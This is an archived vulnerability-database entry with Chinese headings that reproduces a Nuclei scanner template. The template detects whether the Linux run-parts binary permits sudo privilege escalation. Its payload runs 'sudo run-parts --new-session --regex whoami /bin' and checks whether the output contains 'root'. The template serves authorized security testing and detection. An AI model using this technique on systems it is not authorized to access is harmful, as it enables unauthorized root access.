---
title: 'privesc-run-parts: run-parts - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: run parts
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-run-parts.yaml
biupoc_url: https://poc.biu.life/ti/TQvoq2g1e1HiYnmWmu2JQFAYLiS83YUdfqszPVrOHRQzotlGftQ1Vfqjs2BhenhuSQpFkK7WvXsBwdhlz_RICXzY
references:
- https://gtfobins.org/gtfobins/run-parts/
- https://ihsansencan.github.io/privilege-escalation/linux/binaries/run-parts.html
- https://mygit.osfipin.com/release/139076779
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- https://www.bordergate.co.uk/linux-privilege-escalation/
- https://github.com/frizb/Linux-Privilege-Escalation
---

# privesc-run-parts: run-parts - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TQvoq2g1e1HiYnmWmu2JQFAYLiS83YUdfqszPVrOHRQzotlGftQ1Vfqjs2BhenhuSQpFkK7WvXsBwdhlz_RICXzY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：run parts
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The run-parts command in Linux is used to run all the executable files in a directory. It is commonly used for running scripts or commands located in a specific directory, such as system maintenance scripts in /etc/cron.daily. The run-parts command provides a convenient way to execute multiple scripts or commands in a batch manner.

## PoC

```yaml
id: privesc-run-parts

info:
  name: run-parts - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    The run-parts command in Linux is used to run all the executable files in a directory. It is commonly used for running scripts or commands located in a specific directory, such as system maintenance scripts in /etc/cron.daily. The run-parts command provides a convenient way to execute multiple scripts or commands in a batch manner.
  reference:
    - https://gtfobins.github.io/gtfobins/run-parts/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,run-parts,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      run-parts --new-session --regex 'whoami' /bin

  - engine:
      - sh
      - bash
    source: |
      sudo run-parts --new-session --regex 'whoami' /bin

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4b0a00483046022100b45cb313219a24e71be199e7965444e8eae74df5d45845795d2ae512636cd45602210091d4f511f1df6a3c3aa0902004aa7a82bb389ac64628a877ac785feca59559e6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-run-parts-run-parts-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-run-parts-run-parts-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-run-parts.yaml
- https://gtfobins.org/gtfobins/run-parts/
- https://ihsansencan.github.io/privilege-escalation/linux/binaries/run-parts.html
- https://mygit.osfipin.com/release/139076779
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- https://www.bordergate.co.uk/linux-privilege-escalation/
- https://github.com/frizb/Linux-Privilege-Escalation
